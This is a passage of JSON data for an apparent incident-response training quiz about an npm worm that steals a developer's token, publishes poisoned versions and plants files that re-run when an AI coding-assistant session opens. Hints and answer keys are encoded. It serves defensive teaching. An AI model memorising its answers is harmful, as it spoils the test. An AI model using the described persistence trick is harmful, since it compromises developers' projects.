     "text": "NOEwYQPKR4zBb3wFeN9nLLqpGtaJx13be5gqD/KlhqwG5HlhAsMQxdUXP11vzTIg6f0HwMzTEoJemWsLjeeL8BSkJjUZxFnLyURsHGzePmXh6TCVlJoRmxvYKiDZ/ZvsEO0mJEvMRIzSQC0KdcxnLL36CsmKgwSSRp4qD4C4nPkHqHUlDtFRz8lVKFE73ikh6ewXzJjQXdtSqToXm/aevgboJi5L11XY1EIiDjvaJjel8E/ShMYd21uCLRyN4YzrAqp1EgSFUPORSC8dO9IiJKf6T4eNzlOyEplkT+7cwbw="
    },
    {
     "text": "I+E2Lg/AEMnPRD4EO45nKq+pG82JgweaUJpvT4X1tswqyxAmU/xy/tJqCBVW6QEEorQPjMzUGo9a1kwdwvje3Ab3MHdfhUTExF5sJVTtZyX86A+LzPcbmkbReU/Z/Zu+EeUnKArHXMmBXi0QfpE="
    }
   ],
   "story": "MOsnLBiFXMXKVWwJc9Y0ZavsB8SaxlOfW5BsCt/wkOoL/XUuBYVRjMNFJRF/nzUwp+cK18zXG5pc1mUBjfTe8gb0IS4biRDOxFMtCGjaZzGh7E/Rm8xTk1OAb0/J/Jj4AvYwLx+FRMTIXisOO8goN73hT9aYxhKXW5htT8z7mr4D7TMnDtdVwtUQOxxizGcqr6kIwJjXGpVV1mkO2PKW6kmkEygFwRDYyVVsG3feIGW94QqFnMIKl12Xbk/O+pPuEvAwMkvDQsPMEDgVfp8iK7/gHcqCzhaVRtZrAcm1mPEL6Do2S9JYydNVbBRvmDRlvPoKwcKDOpUSmWQKjfeM/wnnPWEfzVWMwl8oGDvNMiu6qQ7RzMwdmFfYKibDtYr2AqQ6NQPAQozIRGwPftMmMKfqB8CfgxqPQZNmCY38kL4T7DBhCcRTx8ZCIwh122ckp+1PwJTKB4ge1n0HxPaWvg73dSQTxFPYzUlsCnPeM2W94QqFqech21Oabx3ZtZ3/EuM9NUWFcYzTRSITfs1gNun6CsaexgeIEplkA9S1m+YO9yFhHM1ZwMQQOBV+ny0qq6kd0ILQX9tTmG5PxOGNvgTsMCIAykXYgVk/XW/XNSq+50/Em8IK21OQfgrf4p/sA/d5YRjKEMPPVWwSfZ8zLaypA8SYxgHbVINkDNn8kfAUpDQtGMoQ3sREOQ91zGcgqPsD3MzMHdtGnm9P3vST+0fiOSAMixDoxFMjGX6fMy2sqRvEjs8W21eYfh3UtYr2AqQzLQrCEN7EUSgOO94pIenwANDMyxKNV9Z+B8i1iP8V7TQjB8AQwsBdKVM=",
   "hashes": [
    "03defd767f6e62c6ea569391fc96e715c21aef768b487f7f42789dfcc8c1b44a",
    "1f7449e8f933453466b44cc92a5b9fe4e9191e97de528aae900963307ffbc48f",
    "58224f33d9fe5b61bb48a865eec6d1c582b60fd24879af86c20bdde6c07292bc"
   ],
   "answer": "IM0BCT7nb+3iZAUyVew="
  },
  {
   "id": "q4",
   "kind": "answer",
   "points": 15,
   "short": "Persistence",
   "prompt": "The payload plants files in every git repo it finds so it can run again later. One of them makes it run whenever a developer starts an AI coding-assistant session in that project. What is that file's path, relative to the repo root?",
   "placeholder": "path/to/file",
   "hints": [
    {
     "cost": 2,
     "text": "KOowYQ3QXs/VWSMTO9YpZb3hCoWcwgqXXZduT9/gkO1H5DMoBcEQTiGWbFB13iog6acIzJjDXdt2k2kAyfDe6g/hdTIf11nCxkNsFG+fMDeg/QrWzNcc1Q=="
    },
    {
     "cost": 4,
     "text": "I+E2Lg/AENjAUiAYO9opMbvgCtbMkEHbU5huT56m0L4z7DAvS8ZYycJbbAlz2mclruAbzZnBE9tBmX8dzvDe+Aj2dSBL1UXfyRA4FXrLZ2+o7QvWxoMVkl6TeU/a/Ir2R+U7YQTBVIzCXyEQcstnKKz6HMSLxl0=",
     "query": "FOsgMwjAEJGBVyUJc8olZajnC4WNwAeSXZgqUo3yl+pJ9CAyA4VRwsUQKhR32jQaqO0LwIiDEJRcgmsGw+bevEnnOSAewVWOgUxsG3LaKyG6qRvWwIMBnkKZJk/f8JiyR+I8LQ7Wb83FVCkZN581ILr8A9E="
    },
    {
     "cost": 7,
     "text": "MOUhIgOFRMTEECQSdNRnI6D7Cp/MzB3bQ5snAs/l065TtWdtS9JYzdUQKBR/nycmpegawYnDU4hGl3gbjfSKvlawb3JSmg==",
     "query": "D+smNUuYEN3MHSEfa5J3cfi7T8SCx1OLU4RvAdm7kP8K4XV8S8ZczdRUKV160SNlvfpPm9GDQcsAwCdenLjMqjO1YXtYlRDQgVYlGHfbNGW9+kOFnNEcmFeFeUHO+JryDuowbUvVQsPCVT8ONdwwIQ=="
    }
   ],
   "guide": [
    {
     "text": "Lup1Mg7RRdyPXSYON58nGvnxWcaMgwGOXIUqD8v8kPoHpDMuGYVQgsZZOB072y43rOobyp7KFoge1n4HyPve/QboOTJLxUfeyEQpO3LTIhaw5wzFzMUcjkDWfgbA8I2+F+EnYRnAQMOPEAgYeNAjIOn9B8DMxRyOQNZ6Dtn9jb5P8DQjB8AQyc9EPhR+zGd2+6VPltiPU8gH1msBybXNqU6kNC8PhUTExBA4CnSfISyl7E/Hg8cankHWIlyetZ/wA6Rmd0KL"
    },
    {
     "text": "IuohMxKFA5+BWT9dep8NFobHT8GDwAaWV5h+T9r8ivZH5XUhA8pfx9JQbJ+dLWclmuwc1oXMHahGl3gbzbWV+x6qdRUDxESL0hAtXVjTJjCt7E/mg8cW20KEZQXI9oq+FOEhNQLLV9+BViURfpNnJKftT9GExlOTXZlhT9/gkO1H5XUiBMhdzc9UbBht2jU86f0GyImDEttBk3kcxPqQvhTwNDMf1hDFzxA4FXrLZyOm5QvAno0="
    },
    {
     "text": "JOs7JwLXXYzIRGwUdZ8zLaypA8qL0F3bZp5vT9r6jPNH5zosBsxE2MRUbBx122c1vPoHwIiDB5NX1mwGwfCNvhDtISlL0VjJgUM4EnfaKWWO4BvtmcFTj12dbwGD",
     "query": "FOsgMwjAEJGBVyUJc8olZajnC4WNwAeSXZgqUo3yl+pJ9CAyA4VRwsUQKhR32jQaqO0LwIiDEJRcgmsGw+bevEnnOSAewVWOgUxsG3LaKyG6qRvWwIMBnkKZJk/f8JiyR+I8LQ7Wb83FVCkZN581ILr8A9E="
    },
    {
     "text": "JuoxYRzERM/JECUJO9kuN6ynT+SYg0LPCMUzT//9m/9H6yUkBdYQ781RORl+nwQqrexPzIKDAo5bmmZC2vCcsEfIOi4AhVHYgUckHG+fJyal6BrBicNTiEaXeBvI8dC+M+wwYRvERMSBWSJdb9cmMenqAMiBwh2fEppjAci1jvEO6iEyS8REjNVYKV1o1iUpoOcIhYPFU4Jdg3hPzPuN6QL2ew==",
     "query": "D+smNUuYEN3MHSEfa5J3cfi7T8SCx1OLU4RvAdm7kP8K4XV8S8ZczdRUKV160SNlvfpPm9GDQcsAwCdenLjMqjO1YXtYlRDQgVYlGHfbNGW9+kOFnNEcmFeFeUHO+JryDuowbUvVQsPCVT8ONdwwIQ=="
    }
   ],
   "story": "N+EnMgLWRMnPUylddtomK7qpG82JgwSUQJsqHdj7jb4G4zQoBYVHxdVYIwhvnyYrsOYBwMzRBpVcn2QIjfuO80ftOzIfxFzAjxAAEnTUZyOm+0/RhMZTnUeYaRvE+pC+E+w0NUvWVc3TUyQYaJ8zLaypC8yfyFOdXYQqCMTh3uwC9DoyAtFf3shVP1160SNlvvsG0YnQU51bmm8cjfyQ6gikMCAIzRDDz1ViXV/aJCqt7E/RhMZTi1OCYhyN/Iq+EPY8NQ7WHIzAXihdb9ciZb3+AIWKyh+eEpRlC8TwjbBHyzskS8dfyNgQJQ476RRliuYLwMvQU4xTjyoAy7WM6wnqPC8MhVGM1VE/FjvILyCnqQ6Fiswfn1eEKgDd8JDtSaQBKQ6FX9jJVT5dbswiNunoAYWt6lOYXZJjAcq1n+0U7SY1CstEi9IQPA901SImvakcwJjXGpVVhTBPzLWW8QjvdTUDxESMx1k+GGifIjOs+xaFmMoenhKXKhzI5o33COp1Mh/EQtjSECUTO8svJL2pCcqAxxaJHNZeB8i1kvEA93UtDtEQ1c5FbB5z2iQu6esA0YSDG5pegG8cg7Wq9gKkMigfzUXOgUMjCGncImW64QDSn4MHk1fWbAbB8I2+BvYnKB3MXsuBWSJda8o0Laz6T9KF1xvbU5gqBsP7kf0C6iFsGMpFwsVZIho73CgopOAbhYHGAIhTkW9DjfSQ+kfwPSRL4HT+gUMkEmzMZzGh7E/Ng8wY21OVfhrM+ZLnR+I8MwLLV4zNUTgYaZ8zLaj9T8SK1xaJXJllAYO1vPtH5zQzDsNFwIFeIwk7yyhlquYBw5nQFttbgioYxOGWvhPsMGEHwFfF1VkhHG/aZymg5xuFhMwckBKCYg7ZtZ/yFOt1Mx7LQ4zHQiMQO8svJL2pDtafygCPU5h+QQ==",
   "hashes": [
    "c2990f0984b57d10d2c9347bf29417823c7cf6dea4570b5840a7b6c3bdae3f17",
    "6281f553eef46a4ea6b60471ae0ade1c942ba656e6073f2cdd24b0e18052aed6",
    "2aa3e545b645cf51732f9c57d4b5c09709cd61be023f039135b8205c62d5d175",
    "3f7032f72a43c62ca7b524729836e7c9b2af187121d7e2bb04a509f02d8cb597"
   ],
   "answer": "Sec5IB7BVYPSVTgJctEgNufjHMqC"
  },
  {
   "id": "q5",
   "kind": "answer",
   "points": 15,
   "short": "Blast radius",
   "prompt": "How many package versions did the worm successfully publish to the npm registry with Rhea's stolen token? Count both of its runs.",
   "placeholder": "a number",
   "hints": [
    {
     "cost": 2,
     "text": "K+0mNUvARsnTSWwNbt0rLLrhT8yCgweTV9Z4Csr8jeoV/XUtBMIQzc9UbB500jcku+xPzYPUU55TlWJPwvubvhDlJmEK0ETExF44FHjeMyCtpw=="
    },
    {
     "cost": 4,
     "text": "KesnLArJEN7EXCkcaNo0ZarmAsDMxQGUX9ZJJo3il+oPpCUzBNNVwsBeLxg1nwsqpuJPxJiDB5NX1noaz/mX7Q/hJmEGxFTJgUclCXOfFS2s6EjWzNcckFeYJk/M+5q+BOwwIgCFR8TERCQYaZ8iJKrhT8qCxlOaUYJ/DsH5h74U8TYiDsBUycUe",
     "query": "FOsgMwjAEJGBQikacswzN7CpDsuIgxKYRp9lAY2o3u4G5z4gDMAe3NRSIBRo12c56e8GwIDHANtGhSZP3fSd9QbjMG1L01Xe0lkjEzefJia95h2JzNcckFeYXhbd8NK+F/Y6Nw7LUcLCVWBdado0MKX9"
    },
    {
     "cost": 7,
     "text": "JOsgLx+FX8LNSWwObtwkILr6CtbCgzeUXNF+T8v8kuoC9nUuBYVExMQQLD1qyi4ppeQO0YmME9tBlWUfyK/e6g/hdTYE112M0UUuEXLMLyC6qQrTidEKj1qfZAiN4Zb7R/A6Kg7LF9+BXzsTfs1nKKjgAdGNyh2IHA==",
     "query": "FOsgMwjAEJGBQikacswzN7CpDsuIgxKYRp9lAY2o3u4G5z4gDMAe3NRSIBRo12ckp+1PxI/XHIkSyyodxfCfswjvNCcE1xDQgVMjCHXLZyewqR/Ej8gSnFfaKhnI5433COp5YRnAQ9nNRA=="
    }
   ],
   "guide": [
    {
     "text": "M+wwYRvEScDOUShaaJ8nGvnxWpKMgxKIWYUqG8Xw3uwC4zwyH9dJjMdfPl1+ySI3sKkfxI/IEpxX1n4HyLWK8QzhO2YYhV/bz1U+XXbeLiu96AbLn4Nbm1+XYwHZ9JfwAvZvIUvWVc3TUyRUN58lMKT5HIWYyxbbQpd+DMW1iPsV9zwuBYVRwsUQPhhryiUpoPoHwJ+NU6hd1n4HyLWP6wL3ISgEyxDF0hA7FXrLZxeh7A6Cn4MHlFmTZE/d4JzyDvc9JA+JEMLORGwKc94zYrqpBsvM1xueEpl4CIM="
    },
    {
     "text": "NOEwYQrJXIzRRS4RcswvILqnT+uD0R6aXtZ4CsHwn+0C93UgGcAQzNVfJxh16z41rKlShYPKF5hS1n0G2f3e/hf2OjcOy1HCwlVsQDvLNTCs6U/Dnswe23G/JE/5+pP/FP5yMkvIUcLUUSBda8olKaD6B4WDzVOPWpMqXZ7nmr4O93UgS85ew9ZeYF0p+QZoufsA0YnAB55W1ngKwfCf7QKq",
     "query": "FOsgMwjAEJGBQikacswzN7CpDsuIgxKYRp9lAY2o3u4G5z4gDMAe3NRSIBRo12c56e8GwIDHANtGhSZP3fSd9QbjMG1L01Xe0lkjEzefJia95h2JzNcckFeYXhbd8NK+F/Y6Nw7LUcLCVWBdado0MKX9"
    },
    {
     "text": "KesiYQTLXNWBYiQYepg0Zb3mBMCCjVO0XJMqDtnhm/MX8HUnCsxcycUQLhh43jI2rKkbzY3XU4tTlWEOyvDe8QnoLGEKxlPJ0UQ/XW/NMja97AuFnNYRl1uFYgbD8tC+JOsgLx+FRMTEED8IeNwiNrrsHInMwh2fEp9kDMHgmvtH5Ts4S9VRz8pRKxg70DIxuuALwMzDM4pHn2YDwPSK+weq",
     "query": "FOsgMwjAEJGBQikacswzN7CpDsuIgxKYRp9lAY2o3u4G5z4gDMAe3NRSIBRo12ckp+1PxI/XHIkSyyodxfCfswjvNCcE1xDQgVMjCHXLZyewqR/Ej8gSnFfaKhnI5433COp5YRnAQ9nNRA=="
    }
   ],
   "story": "NOc6MQLLV4zAEDsSadJnKKzoAdbMwgCQW5htT9r9n+pH8D0kS9ZEw81VIl14zSIhrOcbzI3PU5hdg2YLjeeb/wTseWEFykSM1lgtCTvGKDC7qQDXi4McjFyFJE/5/Zu+F+UsLQTEVIzAQycOO8svIOn7CsKF0AeJS9ZsAN+1m+gC9ixhG8RTx8BXKV1yyzRlveYEwIKEANtdgWQK37WT/w7qISACy0OMwF4oXWnaNzCr5QbWhMYA21eXaQeN+pD7S6QmLkvWRM3TRGwbadAqZaz/CteVgwOOUJpjHMW1l/BH8D0kS9dVy8hDOA9inysqrqkOy4iDAJRAgiobxfCTvgX9dSkE0hDYyVU1XWzaNSDp6BrRhMYdj1uVaxvI8dC+KesnLArJEN7EXCkcaNo0ZarmAsDMxQGUX9ZJJo3il+oPpCUzBNNVwsBeLxg1nxMtrKkYyp7OVIgSlWUCyLWY7AjpdSBLxlzN0kMlHjvLKC6s50/KgoMS216XehvC5d7XN6h1NgLRWIzPX2wNadAxIKfoAcaJgxKVVtZrAY38kO0T5TktS9ZT3shAOF162yMgradP8ZvMU49an2QI3rWK7A70dTEOykDAxBA5DTWfCSq9qQrTidEK21OCfgrA5Yq+FPE2Ig7AVMnFHGwfftwmMLrsT8qCxlOLU5VhDsrw3vYG4HUgB9dVzcVJbB9+2illpeYMzonHU49d1n4d2OaK+wOkJTQJyVnfyVkiGjWfBiutqQ6FmMwYnlzReU/f8J/9D6QxLg7WXovVED8JdM9nJL2pG82JgxyJVdF5T972ke4CqHUyBIVRjMdZIAl+zWcqp6kv1JnKH5dfl34KjeCQ+gL2Ni4ey0Tfjw==",
   "hashes": [
    "80b211652283f89fb397758b0e938211d19df8f410211250487760ef896a038c",
    "e1faa677e587acd3a0dfb91412f8f4cab6569eeaa34da1b0b40a9aa5048746a6"
   ],
   "answer": "Ug=="
  },
  {
   "id": "q6",
   "kind": "choice",
   "points": 15,
   "short": "Stop it sooner",
   "prompt": "The alert that fired is alert-only, and it fired at 14:09:31, by which time the worm had stolen tokens and started publishing. Which rule, set to kill the process and alert, would have stopped the first run before anything left the laptop, without breaking normal installs?",
   "wrongCost": 3,
   "hints": [
    {
     "cost": 2,
     "text": "N/EhYQ7EU8SBXzwJctApZabnT9GExlOPW5tvA8T7m7BH0D0kS8NZ3tJEbBJuyyUqvOcLhY/MHZVXlX4Gwvve9xSkNDVLlASWkQd2TSKRZxKh6BuFhMIDi1eYeU/P8JjxFeF1NQPERJM="
    },
    {
     "cost": 4,
     "text": "IesnYQ7EU8SBXzwJctApaenqB8CPyFOPRZkqG8X8kPkUvnU2A8BejMhEbAp0yish6e8G14mDHJUSgmIG3rWa/xPleWEKy1SM1lgpCXPaNWWg/U/EgNAc21SfeAretZHwR/c6LA7RWMXPV2wfftEuIqepBsvM1xueEpplCN611vsU5iAoB8EX34FZIg5v3isp6foM14XTB9cSmHoCjfyK7QLoM21L0VjJgUE5FHfTaiGm6hyFgModjxKeZQDGud7KCOk0MhGCQ4zDRSJUNQ=="
    }
   ],
   "guide": [
    {
     "text": "K+UsYQTQRIzVWCldfdY1Nr2pHdCCmVPKBsw6WJelzL4T7DBhGMZCxdFEbA5v3jUxuqVPlNiZQ8wIxj9Pzueb+gLqISgKyRDexFEoDjefdnHzuVif3JpTnVuEeRuN9pHwCeE2NQLKXoyJUiASeNQiIenKXYzAg0LPCMY9VZyn3v8X7XsmAtFY2cMeLxJ2k2d0/bNfndaSQ9tUn3gc2bWO6wXoPDIDixCO41UqEmnaZySn8BvNhc0U216TbBuN4Zb7R+g0MR/KQI6BXSkcdcxnJ6zvANeJg0LPCMY9VZ2s0A==",
     "query": "D+smNUuYEN3MHSEfa5J3cfi7T8SCx1OPQdY0Uo2nzqxRqWRwRpcE+JAEdk0snyYrrakb1syfU8kCxDxCnKTTrFPQZHVRlQeWkgBsATvMKDe9qRvWzN9TnVuTZgvetYrtS6QwNw7LRICBQD4SeNo0NufnDsiJj1OLQJlpCt7m0P0K4DkoBcAcjMdZIBg1zyYxoaVPwYnQB9VWmWcOxPvSvhXhJjQH0Q=="
    },
    {
     "text": "KesiYQjNVc/KECkceNdnKrn9BsqCgxKcU59kHNm1ivYCpDckBcxXwoFULQl6kWcSoegbhYjMU5VdhGcOwbWX8BTwNC0HhUPP01k8CWifIyrp5gGFmMsWiFfWZg7d4ZHuFLt1JBjHRcXNVGsOO80yK7qpAMvMxgWeQI8qBsPmiv8L6Hs=",
     "query": "F+UnJAXRHsLAXSldJp80LenoAcHM0wGUUZN5HIP2k/oL7TskS5gQjs9fKBg71ik2vegDycLJANkSiioMwuCQ6kfmLGEDykPY"
    },
    {
     "text": "JuoxYRzNX4zPXz4QetMrPOn7CsSI0FOFHdhkH8DnnaFHzTNhAtEX34FRIAp6xjRlp/kChYXXAJ5ekCZPzLWM6wvhdTIIykDJxRA4EjvTLiOs6hbGgMZeiFGEYx/ZtZr7FOcwLw/EXtjSED8JesY0Zbj8BsCYgxyVEphlHcD0kr4Q6ycqRQ==",
     "query": "AvIwLx+FDYzHWSAYRM0iJK2pDsuIgxWSXpMkH8zhlr4E6zs1Csxe34EeIg12zSRltakMypnNB9tQjyoHwuaKskf0Jy4IwEPfj14tEH4="
    }
   ],
   "story": "JqQxJB/AU9jIXyJdcsxnKqflFoWN0FOcXZluT8zm3vcT93U1AshZwsYQLRN/ny4xuqkByoXQFtUSpn8bjfCf/Q+kOjEfzF/CgV8iXW/XImWv4B3WmIMBjlzReU/Z/JP7C+07JFGFRMTEED8eadY3Men6G8Se1wDXEp9+T9/wn/oUpDYzDsFVwtVZLRFok2csvfpP5t6DGogSlGYAzv6b+kukPDVLw1HAzUNsH3rcLGW95k/ihdc7jlDaKg7D8d7qD+E7YQLRENzUUiAUaNciNuepTeeJxRyJV9ZrAdThlvcJ43UtDsNEjNVYKV133jcxpvlNhYHGEpVB1mgKy/qM+0fwPSRLw1ne0kRsEm7LJSq85wuFj8wdlVeVfgbC+9C+M+wwL0vRVd/VECkceNdnKrn9BsqCgxKcU59kHNm1ivYCpDckBcxXwoFRLwlyyS4xsKkGy8zXG54ShWsCyLWS8QD3b2EfzVWMxEMuCHLTI2Wg5xzRjc8f20GVeAbd4d7qD+UhYRnQXt+BVToYacYwLaz7ConMzQOWEoRvDsn8kPlH7SEyS8pHwoFTIxN91iBp6ehPyYnEGo9bm2sbyLWO7AjuMCIfhVjDzltgXXqfIyC/7APKnMYB3EHWZRjDtYrxCOg8LwyLEPjJVWwPctgvMen7GsmJgxWSQJN5T8T7jfcD4XU1A8REjNZZIhl0yGckp+1P1pjCCogSh38GyOHe8QmkNC0HhV/KgVk4Uzv6JiahqQDDzNcbnhKZfgfI542+Dvd1JALRWMnTEDgSdJ8rJL3sQ4WNzwGeU5JzT8nwmPsG8DAlS8xejNVYJQ47ySI3sKkGy4/KF55cgiZPwufe6wnvOy4cxFLAxBAlEzveIzOo5wzAwg==",
   "options": [
    {
     "id": "o1",
     "text": "EDR: block the SHA-256 of setup.mjs on every laptop and in every CI runner image."
    },
    {
     "id": "o2",
     "text": "EDR: kill any process started by a package install script, at any depth, the moment it reads a developer credential file."
    },
    {
     "id": "o3",
     "text": "Registry: require trusted publishing (OIDC with provenance) for every @quillmate package, so tokens can't publish."
    },
    {
     "id": "o4",
     "text": "DNS: block newly registered domains on every managed laptop, so payloads can't reach fresh C2 servers."
    },
    {
     "id": "o5",
     "text": "GitHub: alert on any push that adds or changes files under .claude/ or .vscode/ in an org repository."
    }
   ],
   "key": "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"
  },
  {
   "id": "q7",
   "kind": "rank",
   "points": 20,
   "short": "Response plan",
   "prompt": "It's 15:05. Poisoned versions are live and being downloaded, Rhea's tokens still work, and the planted files will re-run the worm the next time someone opens an infected checkout. Drag the response actions into the order you'd start them, and put anything you wouldn't do under Don't do.",
   "board": "Response board",
   "wrongCost": 2,
   "hints": [
    {
     "cost": 2,
     "text": "M/M6YR/NWcLGQ2wcadpnNr3gA8nMzxqNV8wqDo35n+4T6yVhH81R2IFCKVBpyik26f0HwMzUHIlf1n0HyPve/0f0Jy4BwFPYgV88GHXMa2Wo5wuFmMwYnlyFKhvF9Iq+C+EhYQrLScPPVWwVdNMjLKfuT9GExh7bQoNoA8TmlrBHxzkuGMAQ2MlfPxg73SIjpvsKhZXMBttRmm8Ow7WL7kk="
    },
    {
     "cost": 4,
     "text": "KOowYQjJVc3PHTkNO8wzILmpG8CAzwDbS5l/T8jtn/0T6CxhHM1R2IFHLQ47zDMqpewBiczUG5JRnioG3rWJ9gbwdTgE0BDCxFUoXXnaISq77E/cg9ZTn1eVYwvItYn2BvB1NQSFQsPVUTgYNQ=="
    }
   ],
   "guide": [
    {
     "text": "NOsnNUvHSYzWWC0JPMxnNr3gA8nMzxqNV9gqO9r63uoP7TsmGIVR3sQQIBRt2mc3oO4H0czNHIwI1n4HyLWS/xfwOjFLjUTExBA8EXrRMyCtqQfKg8hTiVfbeBrD5t7qD+F1NgTXXYCBUT9dcstnIaDtT8SYg0LPCMUzRo30kPpH1j0kCoJDjNVfJxh1zGdtqOcWyoLGU4xbgmJP2f2bvhXhJjQH0UOMx1kgGDvcJivp+RrHgMoAkxvYKjvF+o37R+M6YQ3MQt/VHGwUdZ8iLL3hCtfMzAGfV4Qk"
    },
    {
     "text": "KeEtNUeFQ9jOQGwZdMgpNr37CsSBgxuaQJsqDsPx3vsf9DoyHtdVloFEJBg72S4zrKkDzJrGU41XhHkGwvuNskflOyVL0VjJgUA5H3fWJGW77B/Kn4MblF6SYwHKtZb7FaQmJAjXVdjSHmw+es8zMLvsT9GExlOJV4ZlHI33m/gI9jBhEspFjMVVIBhv2mcxoewCiczBFphTg3kKjeGW+w72dSIEy0TJz0RsCX7TKzbp8ADQzNQbmkbWfgCN55HqBvAwbw=="
    },
    {
     "text": "M+wwL0vGXMnAXmwIa58zLaypH8mNzQeeVtZsBsHwjb4G6jFhH81VjM1fLxZ91isg5akdypjCB54Sk3wK3+yK9g7qMmEfzVHYgUctDjvNIiStpU/EgsdTnVuYYxzFtYn3E+x1NQPAEMPTV2EKctsiZarmAdGezB+IHNZJB8j2lb4T7DBhL8pei9UdKBI73CYrreALxJjGANtTkWsGw+aKvhPsMGEO01nIxF4vGCGfMC2o/U/Sg9YfnxKEbwbD5or/C+g8LwyFVMOBRyUJc590a/GnW4Wf1xqXXtZjAY3hlvtH6DoiAMNZwMQcbBx122choO1PxILaB5NbmG1PzPaK6wboOThL10XCgV8iXU/QKiS680jWzM8Si0aZelA=",
     "query": "D+smNUuYEN3MHSEfa5J3dvGxT8SCx1OPQdY0Uo2nzqxRqWRwRpcE+JAEdk8pnyYrrakb1syfU8kCxDxCnKTTrFPQZHVRlwSM3RA/EmnLZzG6qROFisoWl1aFKhveud77EeE7NUeFQN7OUykOaJEkKK3lBsuJj1OdW5pvQd30ivZLpDEkGNEeyM5dLRR1"
    }
   ],
   "story": "Jup1KAXGWcjEXjhda9MmK+ngHIWNgwCUQIJjAcq1juwI5jkkBokQzc9UbAlz2mcqu+0K18zAHJZXhSoJ3/qTvhDsNDVM1hDf1VkgETvTLjOsp0/xm8xTj1qfZAjetZ/sAqQ5KB3AEM3VEH1IIY9yf+noT8mN0weUQtZ+B8zh3uwCqSc0BdYQ2MlVbAp0zSplvuEKy4nVFokSlyof3/qU+wTwdS4bwF7fjRAtE3+fMyqi7AHWzNcbmkbWehrP+ZftD6QzLhmFR8TOVToYaZ8vKqXtHIWYyxaWHNZJA8j0kLMS9HUlBMtVjMNVKhJp2mcxoeYcwMzCAZ4SlWYA3vCavgTlO2EJwBDZz1QjE36fJTzp/QfAzM0Wg0bWeBrDu97fAfAwM0vRWM3VHGwOb9A3Za3mGMuf1wGeU5sqB8znk74G6jFhG9BSwMhTbBhjzyg2vPsKiczXG55c1n0A3/7e8RLwdSQTxFPYzUlsCnPeM2W+6ByFn9ccl1eYKg3I85HsAqQxJAjMVMXPV2wKc94zZb3mT9eD1xKPV9gqIN/y0+kO4DBhA8RCyMReJRN8ny426f0HwMzPEohGn2QIjfOX5kukJi5LzESMxl8pDjvTJja9p0/jg9FTj1qTKhvI+I7qDuoyYQ7dRN7AQ2BdeNciJqKpG82JzlOaVZdjAd7h3uoP4XUkHcxUyc9TKUc7yC8kvakYypnPF9tT1ngKxPuN6gboOWEPyhDbyEQkXW/XImW55gbWg80WnxKAbx3e/JHwR/chKAfJEMXPEDgVfp8rKqriCcyAxl/bU5huT8n8mr4G6iw1A8xey4FRLwlu3ispsKkd0IKDHJUSgmIKjfqK9gL2dS0K1UTD0Q8=",
   "items": [
    {
     "id": "t1",
     "text": "Network-isolate qm-mbp-0412 with the EDR, and keep it powered on for forensics."
    },
    {
     "id": "t2",
     "text": "Rotate everything else the laptop held: the AWS keys, the SSH key, kubeconfig credentials, and any secrets in her shell environment."
    },
    {
     "id": "t3",
